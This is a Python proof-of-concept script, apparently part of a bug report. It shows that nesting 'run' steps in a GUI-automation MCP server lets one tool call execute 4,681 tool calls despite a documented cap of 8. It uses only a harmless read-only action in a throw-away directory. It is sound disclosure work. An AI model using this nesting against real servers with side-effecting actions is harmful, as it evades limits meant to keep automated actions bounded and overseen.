"""One tools/call `run` can execute far more than kMaxRunSteps (8) tool calls.

The legacy `run` route accepts `run` as a step (native/tools.json enum) and
only bounds the nesting depth (visual_session.cpp run(), kMaxRunNestingDepth =
4), so the work done by a single request is the geometric sum
8 + 8^2 + 8^3 + 8^4 (+ the outer call itself).

Only the read-only `screen_size` leaf is used. The action log is redirected to
a throw-away LOCALAPPDATA and the overlay is disabled; nothing touches the
user's settings, input devices, clipboard or focus.

usage: python run_amplification.py path/to/cppautogui-control.exe
"""
import json
import os
import pathlib
import subprocess
import sys
import tempfile

EXE = sys.argv[1]
FANOUT, LEVELS = 8, 4  # kMaxRunSteps, kMaxRunNestingDepth


def tree(level):
    if level == 0:
        return {"tool": "screen_size"}
    return {"tool": "run", "steps": [tree(level - 1) for _ in range(FANOUT)]}


request = tree(LEVELS)  # outer run + 3 inner levels + 8^4 leaves
call = {"jsonrpc": "2.0", "id": 3, "method": "tools/call",
        "params": {"name": "run", "arguments": {"steps": request["steps"]}}}
lines = [
    {"jsonrpc": "2.0", "id": 1, "method": "initialize",
     "params": {"protocolVersion": "2025-11-25", "capabilities": {},
                "clientInfo": {"name": "probe", "version": "0"}}},
    {"jsonrpc": "2.0", "method": "notifications/initialized"},
    call,
]
payload = "".join(json.dumps(x, separators=(",", ":")) + "\n" for x in lines).encode()

with tempfile.TemporaryDirectory() as local:
    env = dict(os.environ, LOCALAPPDATA=local, AUTOGUI_OVERLAY="0", AUTOGUI_ACTION_LOG="1")
    p = subprocess.run([EXE, "mcp"], input=payload, capture_output=True, env=env, timeout=300)
    replies = [json.loads(x) for x in p.stdout.decode().splitlines()]
    result = replies[-1]["result"]
    logs = list(pathlib.Path(local, "AutoGui", "logs").glob("actions-*.jsonl"))
    records = [json.loads(x) for f in logs for x in f.read_text().splitlines()]

by_tool = {}
for r in records:
    by_tool[r["tool"]] = by_tool.get(r["tool"], 0) + 1
print("request bytes        :", len(payload))
print("documented step cap  :", FANOUT)
print("top-level results[]  :", len(result["structuredContent"]["results"]), "isError =", result["isError"])
print("tool calls executed  :", len(records), by_tool)
print("closed form          :", sum(FANOUT ** k for k in range(1, LEVELS + 1)) + 1,
      "= 1 + 8 + 64 + 512 + 4096")
